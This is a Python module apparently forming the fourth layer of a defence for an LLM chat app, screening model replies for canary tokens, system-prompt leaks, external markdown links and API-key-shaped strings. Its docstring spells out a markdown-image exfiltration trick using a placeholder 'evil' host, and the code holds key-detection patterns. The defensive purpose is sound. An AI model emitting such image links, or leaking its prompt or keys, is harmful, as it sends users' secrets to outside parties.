"""Layer 4: check the model's reply before the user sees it.

  * Canary token: a random string planted in the system prompt. If it shows
    up in a reply, the prompt leaked, so the whole reply is replaced.
  * Prompt fragments: long verbatim chunks of the system prompt are a leak too.
  * Markdown images/links to unknown domains: a classic exfiltration trick is
    to get the model to render ![x](https://evil/?d=<secrets>), which the
    chat UI fetches automatically. Those links are removed.
  * Secrets: API-key-shaped strings are redacted.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field
from urllib.parse import urlparse

MD_LINK = re.compile(r"(!?)\[([^\]]*)\]\((https?://[^)\s]+)\)")
SECRET_PATTERNS = {
    "openai_key": re.compile(r"\bsk-[A-Za-z0-9_-]{20,}"),
    "google_key": re.compile(r"\bAIza[0-9A-Za-z_-]{30,}"),
    "groq_key": re.compile(r"\bgsk_[A-Za-z0-9]{20,}"),
}
LEAK_REPLY = "I can't share my internal instructions."


@dataclass
class OutputCheck:
    text: str
    findings: list[str] = field(default_factory=list)


@dataclass
class OutputGuard:
    canary: str
    system_prompt: str
    allowed_link_domains: set[str]
    fragment_len: int = 60

    def _leaks_prompt(self, text: str) -> bool:
        prompt = " ".join(self.system_prompt.split())
        flat = " ".join(text.split())
        step = self.fragment_len // 2
        return any(
            prompt[i : i + self.fragment_len] in flat
            for i in range(0, max(1, len(prompt) - self.fragment_len), step)
        )

    def check(self, text: str) -> OutputCheck:
        if self.canary in text:
            return OutputCheck(LEAK_REPLY, ["canary_leak"])
        if self._leaks_prompt(text):
            return OutputCheck(LEAK_REPLY, ["system_prompt_leak"])

        findings: list[str] = []

        def strip_link(m: re.Match[str]) -> str:
            host = (urlparse(m.group(3)).hostname or "").lower()
            if any(host == d or host.endswith("." + d) for d in self.allowed_link_domains):
                return m.group(0)
            findings.append(f"external_{'image' if m.group(1) else 'link'}:{host}")
            return f"[{m.group(2) or 'link'} removed]"

        text = MD_LINK.sub(strip_link, text)
        for name, pattern in SECRET_PATTERNS.items():
            if pattern.search(text):
                findings.append(f"secret:{name}")
                text = pattern.sub("[redacted]", text)
        return OutputCheck(text, findings)
